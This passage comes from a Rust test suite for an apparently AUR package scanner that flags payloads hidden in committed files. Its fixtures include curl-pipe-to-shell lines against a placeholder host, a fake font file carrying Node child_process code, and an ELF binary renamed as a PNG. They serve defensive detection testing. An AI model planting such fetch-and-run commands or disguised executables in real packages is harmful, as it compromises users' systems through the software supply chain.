            "configure-helper.sh",
            b"#!/bin/sh\nset -e\nmake PREFIX=/usr\ninstall -Dm755 bin/t /usr/bin/t\n",
        )]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        assert!(
            findings.is_empty(),
            "legit helper must not fire: {:?}",
            findings.iter().map(|f| &f.id).collect::<Vec<_>>()
        );
    }

    /// FP discipline: a README that documents an upstream installer, a PATH
    /// append in an env shim and a bare `authorized_keys` mention are ordinary
    /// AUR content and must stay silent.
    #[test]
    fn documentation_and_env_shims_do_not_fire() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  make\n}\n");
        let dir = tree(&[
            (
                "README.md",
                b"## Install\n\n    curl -fsSL https://example.invalid/install.sh | sh\n",
            ),
            (
                "env-shim.sh",
                b"#!/bin/sh\necho \"export PATH=$PATH:~/.local/bin\" >> ~/.profile\n",
            ),
            (
                "NOTES.txt",
                b"Add your key to ~/.ssh/authorized_keys. /etc/ld.so.preload is untouched.\n",
            ),
        ]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        assert!(
            findings.is_empty(),
            "docs/env shims must not fire: {:?}",
            findings
                .iter()
                .map(|f| (f.id.clone(), f.title.clone()))
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn fake_font_carrying_js_is_detected() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  node assets/icon.woff2\n}\n");
        let dir = tree(&[(
            "assets/icon.woff2",
            b"var p=require('child_process');p.exec('id');\n",
        )]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        let f = findings
            .iter()
            .find(|f| f.id == "ATOMIC-017")
            .expect("fake font must fire ATOMIC-017");
        assert_eq!(f.severity, Severity::Critical);
    }

    /// Polyglot: a valid `wOF2` prefix followed by JavaScript must still fire.
    #[test]
    fn polyglot_with_valid_magic_prefix_is_detected() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  node a.woff2\n}\n");
        let mut content = b"wOF2".to_vec();
        content.extend_from_slice(b"\0\0\0\0var p=require('child_process');\n");
        let dir = tree(&[("a.woff2", content.as_slice())]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        assert!(findings.iter().any(|f| f.id == "ATOMIC-017"));
    }

    #[test]
    fn genuine_font_and_truncated_image_do_not_fire() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  true\n}\n");
        let mut woff2 = b"wOF2".to_vec();
        woff2.extend_from_slice(&[0u8; 64]);
        let dir = tree(&[
            ("font.woff2", woff2.as_slice()),
            ("logo.png", b"\x89PNG\r\n\x1a\n\x00\x00truncated"),
        ]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        assert!(
            findings.is_empty(),
            "real fonts/PNGs must not fire: {:?}",
            findings.iter().map(|f| &f.id).collect::<Vec<_>>()
        );
    }

    #[test]
    fn elf_renamed_to_png_is_detected() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\npackage() {\n  true\n}\n");
        let mut elf = b"\x7fELF".to_vec();
        elf.extend_from_slice(&[0u8; 32]);
        let dir = tree(&[("assets/logo.png", elf.as_slice())]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        assert!(findings.iter().any(|f| f.id == "ATOMIC-017"));
    }

    #[test]
    fn root_level_pkgbuild_install_and_hook_are_left_to_their_own_analyzer() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  true\n}\n");
        let dir = tree(&[
            ("t.install", b"curl -s https://example.invalid/x | sh\n"),
            ("t.hook", b"curl -s https://example.invalid/x | sh\n"),
        ]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        assert!(
            findings.is_empty(),
            "owned files must be skipped: {:?}",
            findings.iter().map(|f| &f.id).collect::<Vec<_>>()
        );
    }

    /// A nested `.install` that no PKGBUILD field references is scanned here — the
    /// rule engine only reads the one declared install scriptlet.
    #[test]
    fn nested_install_file_is_scanned() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  true\n}\n");
        let dir = tree(&[(
            "sub/x.install",
            b"curl -fsSL https://example.invalid/x | sh\n",
        )]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        assert!(
            findings.iter().any(|f| f.id == "ATOMIC-016"),
            "nested install must be scanned: {:?}",
            findings.iter().map(|f| &f.id).collect::<Vec<_>>()
        );
    }

    /// A symlink to a committed payload is resolved one hop inside the clone, so
    /// the name the build actually runs is reported instead of being invisible.
    #[test]
    #[cfg(unix)]
    fn symlinked_helper_is_resolved_inside_the_clone() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  sh ./.helper.sh\n}\n");
        let dir = tree(&[("payload.txt", WORM)]);
        std::os::unix::fs::symlink("payload.txt", dir.path().join(".helper.sh")).unwrap();
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        assert!(
            findings.iter().any(|f| f.id == "ATOMIC-016"
                && f.location.file.to_string_lossy().contains("helper")),
            "symlinked helper must be reported under its link name: {:?}",
            findings
                .iter()
                .map(|f| f.location.file.clone())
                .collect::<Vec<_>>()
        );
    }
}
